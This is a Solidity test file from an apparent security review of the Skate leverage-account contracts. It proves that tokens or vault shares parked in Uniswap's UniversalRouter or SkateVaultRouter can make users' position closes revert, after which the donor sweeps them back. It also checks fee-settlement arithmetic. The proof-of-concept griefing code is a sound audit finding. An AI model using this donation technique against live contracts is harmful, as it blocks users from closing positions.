// SPDX-License-Identifier: GPL-2.0-or-later
pragma solidity 0.8.28;

import {IOracle} from "../../lib/bundler3/lib/morpho-blue/src/interfaces/IOracle.sol";
import {Call} from "../../lib/bundler3/src/interfaces/IBundler3.sol";
import {IV4Router} from "@uniswap/v4-periphery/src/interfaces/IV4Router.sol";
import {Commands} from "../../lib/universal-router/contracts/libraries/Commands.sol";

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC4626} from "@openzeppelin/contracts/interfaces/IERC4626.sol";

import {SkateAccount, Swap, ChunkParams} from "../../src/SkateAccount.sol";
import {SkateVaultRouter} from "../../src/SkateVaultRouter.sol";
import {SkateMockSparkVault} from "../../src/mocks/SkateMockSparkVault.sol";
import {SkateBundles} from "../SkateBundles.sol";
import {SkateAccountV5Base} from "../SkateAccountV5.t.sol";
import {SkateTestBase} from "../SkateLeverage.t.sol";

/// @notice HS (settle hunt, 2026-10-29 final review). Sales settle UniversalRouter's whole balance
/// (CONTRACT_BALANCE). A collateral donation parked there is sold with the seller's collateral, and V4Router's
/// per-hop floor (minHopPriceX36) is checked on the whole input, donation included. A donation large enough to move
/// the average price past the floor's slack reverts the sale; the donor (or anyone) then sweeps it back.
/// Plus confirmations of the buy-side settle arithmetic (fee cut, fee rise on a keeper fill).
contract HSSettleTest is SkateAccountV5Base {
    uint256 internal constant SLIP = 30; // SDK DEFAULT_SLIPPAGE_BPS
    uint256 internal constant LOSS = 180; // DEFAULT_MAX_ORACLE_DEVIATION_BPS + slippage

    /* HELPERS */

    function _router() internal view returns (address) {
        return d.uniswap.universalRouter;
    }

    function _donate(address token, uint256 amount) internal {
        deal(token, attacker, amount);
        vm.prank(attacker);
        (bool ok,) = token.call(abi.encodeWithSignature("transfer(address,uint256)", _router(), amount));
        assertTrue(ok);
    }

    function _sweepTo(address token, address to) internal {
        bytes[] memory inputs = new bytes[](1);
        inputs[0] = abi.encode(token, to, uint256(0));
        vm.prank(to);
        (bool ok,) = _router().call(
            abi.encodeWithSignature(
                "execute(bytes,bytes[],uint256)", abi.encodePacked(uint8(Commands.SWEEP)), inputs, block.timestamp
            )
        );
        assertTrue(ok, "sweep");
    }

    /// @dev swap.ts oracleFloorX36(price, "sellCollateral", LOSS) and oracleMinOut.
    function _floor() internal view returns (uint256) {
        return IOracle(mp().oracle).price() * (10_000 - LOSS) / 10_000;
    }

    function _oracleMin(uint256 amountIn) internal view returns (uint256) {
        return (amountIn * _floor() + 1e36 - 1) / 1e36;
    }

    /// @dev account.ts accountReduceTx for planClose(receive "loan"): collateralToSell max, router and account minimum
    /// 1, per-hop floor raised to the plan's minimum over the planned amount.
    function _sdkWholeSale() internal returns (SkateAccount.ReduceParams memory p) {
        uint256 col = pos(NVDA, acct).collateral;
        uint256 expected = quote(NVDA, address(nvda()), col);
        uint256 planned = expected * (10_000 - SLIP) / 10_000;
        uint256 minLoanOut = planned > _oracleMin(col) ? planned : _oracleMin(col);
        uint256 perUnit = minLoanOut * 1e36 / col;
        uint256 minPrice = perUnit > _floor() ? perUnit : _floor();
        p = SkateAccount.ReduceParams({
            market: mp(),
            repayShares: type(uint256).max,
            collateralToSell: type(uint256).max,
            minLoanOut: 1,
            maxOracleDeviationBps: uint16(LOSS),
            withdrawRest: false,
            deadline: block.timestamp + DEADLINE,
            swap: Swap({
                target: _router(),
                spender: address(0),
                prefund: true,
                data: SkateBundles.swapCalldata(
                    market(NVDA).poolKey, address(nvda()), SkateBundles.Bounds(1, minPrice), acct, block.timestamp + DEADLINE
                )
            })
        });
    }

    /// @dev planDecrease-style partial sale: half the collateral, a quarter of the debt, router floor = oracle floor.
    function _sdkPartialSale() internal returns (SkateAccount.ReduceParams memory p) {
        uint256 sell = pos(NVDA, acct).collateral / 3;
        uint256 expected = quote(NVDA, address(nvda()), sell);
        uint256 planned = expected * (10_000 - SLIP) / 10_000;
        uint256 minLoanOut = planned > _oracleMin(sell) ? planned : _oracleMin(sell);
        p = SkateAccount.ReduceParams({
            market: mp(),
            repayShares: pos(NVDA, acct).borrowShares * 2 / 5,
            collateralToSell: sell,
            minLoanOut: minLoanOut,
            maxOracleDeviationBps: uint16(LOSS),
            withdrawRest: false,
            deadline: block.timestamp + DEADLINE,
            swap: Swap({
                target: _router(),
                spender: address(0),
                prefund: true,
                data: SkateBundles.swapCalldata(
                    market(NVDA).poolKey,
                    address(nvda()),
                    SkateBundles.Bounds(minLoanOut, _floor()),
                    acct,
                    block.timestamp + DEADLINE
                )
            })
        });
    }

    function _reduceCall(SkateAccount.ReduceParams memory p) internal returns (bool ok, bytes4 sel) {
        vm.prank(user);
        bytes memory ret;
        (ok, ret) = acct.call(abi.encodeCall(SkateAccount.reduce, (p)));
        if (!ok && ret.length >= 4) sel = bytes4(ret);
    }

    /// @dev Whether `data` sent to `to` by `from` reverts with a donation of `bps` of `base` collateral parked in the
    /// router (state restored after).
    function _tries(address to, address from, bytes memory data, uint256 base, uint256 bps)
        internal
        returns (bool reverted, bytes4 sel)
    {
        uint256 s = vm.snapshotState();
        _donate(address(nvda()), base * bps / 10_000);
        vm.prank(from);
        (bool ok, bytes memory ret) = to.call(data);
        vm.revertToState(s);
        reverted = !ok;
        if (reverted && ret.length >= 4) sel = bytes4(ret);
    }

    /// @dev The smallest donation (in bps of `base` collateral, to ~1%) that reverts `data` sent to `to` by `from`:
    /// doubling steps, then bisection. Zero when even 1,000x doesn't.
    function _tripPoint(address to, address from, bytes memory data, uint256 base)
        internal
        returns (uint256 tripBps, bytes4 sel)
    {
        uint256 lo;
        uint256 hi = 100;
        bool reverted;
        for (; hi <= 10_000_000; hi *= 2) {
            (reverted, sel) = _tries(to, from, data, base, hi);
            if (reverted) break;
            lo = hi;
        }
        if (!reverted) return (0, bytes4(0));
        while (hi - lo > hi / 100 + 1) {
            uint256 mid = (lo + hi) / 2;
            (bool r, bytes4 sm) = _tries(to, from, data, base, mid);
            if (r) (hi, sel) = (mid, sm);
            else lo = mid;
        }
        tripBps = hi;
    }

    /// @dev USDG value at the oracle of `bps` of `base` NVDA.
    function _usd(uint256 base, uint256 bps) internal view returns (uint256) {
        return value(NVDA, base * bps / 10_000) / 1e6;
    }

    /* SALES: a router donation can revert them */

    // Account whole-position sale (planClose receive "loan" through accountReduceTx): a collateral donation in
    // UniversalRouter reverts it on V4TooLittleReceivedPerHopSingle once it moves the average price past the plan's
    // slippage slack. The account's own checks pass (they only see more proceeds). The donor sweeps it back.
    function test_HS_wholeSaleRevertsOnRouterDonation() public {
        openFirst(10e18, 30_000);
        SkateAccount.ReduceParams memory p = _sdkWholeSale();
        uint256 col = pos(NVDA, acct).collateral;

        uint256 s = vm.snapshotState();
        (bool ok,) = _reduceCall(p);
        assertTrue(ok, "baseline close lands");
        vm.revertToState(s);

        (uint256 tripBps, bytes4 sel) = _tripPoint(acct, user, abi.encodeCall(SkateAccount.reduce, (p)), col);
        emit log_named_uint("position collateral (1e18)", col);
        emit log_named_uint("trip donation, bps of the collateral sold", tripBps);
        emit log_named_uint("trip donation, USDG at the oracle", _usd(col, tripBps));
        assertGt(tripBps, 0, "some donation trips the close");
        assertEq(sel, IV4Router.V4TooLittleReceivedPerHopSingle.selector, "the router's per-hop floor");

        uint256 donation = col * tripBps / 10_000;
        _donate(address(nvda()), donation);
        (ok, sel) = _reduceCall(p);
        assertFalse(ok, "close reverts while the donation sits there");
        assertEq(nvda().balanceOf(_router()), donation, "the donation survives the revert");
        uint256 before = nvda().balanceOf(attacker);
        _sweepTo(address(nvda()), attacker);
        assertEq(nvda().balanceOf(attacker) - before, donation, "the donor takes it all back");
        (ok,) = _reduceCall(p);
        assertTrue(ok, "the close lands once the router is empty");
    }

    // A partial sale's router floor is the oracle floor (LOSS bps), so it takes a larger donation.
    function test_HS_partialSaleTripPoint() public {
        openFirst(10e18, 30_000);
        SkateAccount.ReduceParams memory p = _sdkPartialSale();
        uint256 s = vm.snapshotState();
        (bool ok,) = _reduceCall(p);
        assertTrue(ok, "baseline partial sale lands");
        vm.revertToState(s);
        (uint256 tripBps, bytes4 sel) =
            _tripPoint(acct, user, abi.encodeCall(SkateAccount.reduce, (p)), p.collateralToSell);
        emit log_named_uint("partial sale: trip donation, bps of the collateral sold", tripBps);
        emit log_named_uint("partial sale: trip donation, USDG at the oracle", _usd(p.collateralToSell, tripBps));
        emit log_named_bytes32("selector", bytes32(sel));
        assertEq(sel, IV4Router.V4TooLittleReceivedPerHopSingle.selector, "the router's per-hop floor");
    }

    // The wallet close bundle (buildDeleverageBundle, collateralToSell max) settles the balance too.
    function test_HS_walletCloseBundleTripPoint() public {
        openPosition(NVDA, 10e18, 30_000);
        uint256 col = pos(NVDA, user).collateral;
        uint256 expected = quote(NVDA, address(nvda()), col);
        uint256 planned = expected * (10_000 - SLIP) / 10_000;
        uint256 minLoanOut = planned > _oracleMin(col) ? planned : _oracleMin(col);
        Call[] memory bundle = SkateBundles.deleverage(
            ctx(NVDA, user),
            type(uint256).max,
            type(uint256).max,
            SkateBundles.Bounds(minLoanOut, _floor()),
            false
        );
        bytes memory data = abi.encodeWithSignature("multicall((address,bytes,uint256,bool,bytes32)[])", bundle);
        uint256 s = vm.snapshotState();
        vm.prank(user);
        (bool ok,) = address(d.bundler3).call(data);
        assertTrue(ok, "baseline wallet close lands");
        vm.revertToState(s);
        (uint256 tripBps, bytes4 sel) = _tripPoint(address(d.bundler3), user, data, col);
        emit log_named_uint("wallet close: trip donation, bps of the collateral sold", tripBps);
        emit log_named_uint("wallet close: trip donation, USDG at the oracle", _usd(col, tripBps));
        emit log_named_bytes32("selector", bytes32(sel));
        assertEq(sel, IV4Router.V4TooLittleReceivedPerHopSingle.selector, "the router's per-hop floor");
    }

    /* BUYS: the settle arithmetic */

    // A fee cut between plan and landing (applies at once): the account sends more than the planned routeIn, the
    // router settles routeIn, sweeps the rest to the account, and the account refunds it to the owner.
    function test_HS_feeCutBetweenPlanAndLandingRefundsOwner() public {
        SkateAccount.OpenParams memory p = openArgs(10e18, 30_000, urSwap(address(d.usdg)));
        uint256 planned = afterFee(p.borrowAssets); // planned at FEE_BPS, rounded up as v9+
        p.swap = urBuy(planned);
        factory.setMarket(mp(), true, 0);
        uint256 before = usdg().balanceOf(user);
        vm.prank(user);
        factory.createAndCall(abi.encodeCall(SkateAccount.open, (p)));
        assertEq(usdg().balanceOf(user) - before, p.borrowAssets - planned, "the planned fee comes back to the owner");
        assertEq(usdg().balanceOf(_router()), 0, "nothing left in the router");
        assertEq(usdg().balanceOf(acct), 0, "nothing left in the account");
    }

    // A keeper fill planned at a cut fee that a rise (still under the order's cap) overtakes: the account sends less
    // than the route settles, so the fill reverts (N-3)... unless loan token parked in the router covers the gap, in
    // which case the donor's tokens fill it and the rest of the donation goes to the owner.
    function test_HS_keeperFillAcrossRise() public {
        _place(); // order fee cap = FEE_BPS (5)
        factory.setMarket(mp(), true, 1); // cut: applies at once
        vm.warp(vm.getBlockTimestamp() + 60);
        (uint256 loanIn, uint256 borrow) = _next();
        uint256 planned = fillIn(loanIn + borrow, orderOf(_id()).feeBps); // min(1, 5) = 1 bp
        Swap memory s = urBuy(planned);
        factory.setMarket(mp(), true, 5); // rise back to the cap (FEE_DELAY 0 in tests: in force now)
        uint256 sent = fillIn(loanIn + borrow, 5);
        assertLt(sent, planned);

        uint256 snap = vm.snapshotState();
        vm.prank(keeper, keeper);
        (bool ok,) = acct.call(abi.encodeCall(SkateAccount.fillChunk, (_id(), 1, s)));
        assertFalse(ok, "settle names more than the router holds");
        vm.revertToState(snap);

        uint256 donation = 20e6;
        _donate(address(d.usdg), donation);
        uint256 before = usdg().balanceOf(user);
        vm.prank(keeper, keeper);
        account().fillChunk(_id(), 1, s);
        assertEq(usdg().balanceOf(user) - before, donation - (planned - sent), "the donor covered the gap");
        assertEq(usdg().balanceOf(_router()), 0);
    }
}

/// @notice HS-1's vault variant (Earn): a whole close through SkateVaultRouter redeems every share the router holds
/// (redeem(max)), so shares parked there join the sale. When the vault's idle USDG covers the close but not the
/// close plus the parked shares, Spark's vault refuses the redemption and the close reverts. The donor takes the
/// shares back through the router.
contract HSVaultSaleTest is SkateTestBase {
    SkateMockSparkVault internal vault;
    SkateVaultRouter internal router;
    uint256 internal sp;
    address internal acct;

    function setUp() public {
        vm.warp(1_790_000_000);
        _deploy();
        Deployment memory dm = d;
        addMarkets(dm, address(this), address(this), addedCollaterals());
        for (uint256 i = d.markets.length; i < dm.markets.length; ++i) {
            d.markets.push(dm.markets[i]);
        }
        sp = d.markets.length - 1;
        vault = SkateMockSparkVault(address(market(sp).token));
        router = dm.vaultRouter;
        acct = d.accountFactory.accountOf(user);
        vm.startPrank(user);
        d.usdg.faucet();
        d.usdg.faucet();
        d.usdg.approve(acct, type(uint256).max);
        vm.stopPrank();
    }

    function _open() internal {
        uint256 swapIn = 10_000e6 - (10_000e6 * EARN_FEE_BPS + 9_999) / 10_000;
        SkateAccount.OpenParams memory p = SkateAccount.OpenParams({
            market: market(sp).params,
            depositCollateral: 0,
            depositLoan: 2_000e6,
            borrowAssets: 8_000e6,
            minCollateralOut: vault.previewDeposit(swapIn),
            maxOracleDeviationBps: 10,
            deadline: block.timestamp + DEADLINE,
            maxFeeBps: 100,
            maxLtv: 1e18,
            swap: Swap({
                target: address(router),
                spender: address(0),
                prefund: true,
                data: abi.encodeCall(SkateVaultRouter.deposit, (IERC4626(address(vault)), acct, swapIn, 1))
            })
        });
        vm.prank(user);
        d.accountFactory.createAndCall(abi.encodeCall(SkateAccount.open, (p)));
    }

    /// @dev accountReduceTx's whole vault sale: redeem(max) with a 1-wei minimum.
    function _wholeClose() internal view returns (SkateAccount.ReduceParams memory) {
        return SkateAccount.ReduceParams({
            market: market(sp).params,
            repayShares: type(uint256).max,
            collateralToSell: type(uint256).max,
            minLoanOut: 1,
            maxOracleDeviationBps: 10,
            withdrawRest: false,
            deadline: block.timestamp + DEADLINE,
            swap: Swap({
                target: address(router),
                spender: address(0),
                prefund: true,
                data: abi.encodeCall(SkateVaultRouter.redeem, (IERC4626(address(vault)), acct, type(uint256).max, 1))
            })
        });
    }

    function test_HS_vaultWholeCloseRevertsOnParkedShares() public {
        _open();
        uint256 shares = d.morpho.position(market(sp).id, acct).collateral;
        uint256 assets = vault.convertToAssets(shares);
        // The donor holds 50 USDG of shares from before.
        deal(address(d.usdg), attacker, 50e6);
        vm.startPrank(attacker);
        IERC20(address(d.usdg)).approve(address(vault), 50e6);
        uint256 parked = vault.deposit(50e6, attacker);
        vm.stopPrank();
        // Spark's Liquidity Layer deploys the vault's USDG down to the close plus 20 USDG.
        vault.setStrictLiquidity(true);
        vault.take(IERC20(address(d.usdg)).balanceOf(address(vault)) - (assets + 20e6));

        SkateAccount.ReduceParams memory r = _wholeClose();
        uint256 s = vm.snapshotState();
        vm.prank(user);
        SkateAccount(acct).reduce(r);
        vm.revertToState(s);

        // The donor parks its shares in the router.
        vm.prank(attacker);
        IERC20(address(vault)).transfer(address(router), parked);

        vm.prank(user);
        vm.expectRevert(bytes("SparkVault/insufficient-liquidity"));
        SkateAccount(acct).reduce(r);

        // The donor redeems one share through the router; the rest of what it parked comes back to it.
        uint256 one = vault.convertToShares(1e6);
        vm.prank(attacker);
        router.redeem(IERC4626(address(vault)), attacker, one, 1);
        assertEq(IERC20(address(vault)).balanceOf(address(router)), 0, "router empty");
        assertEq(IERC20(address(vault)).balanceOf(attacker), parked - one, "the donor got the rest back");
        vm.prank(user);
        SkateAccount(acct).reduce(r);
    }
}
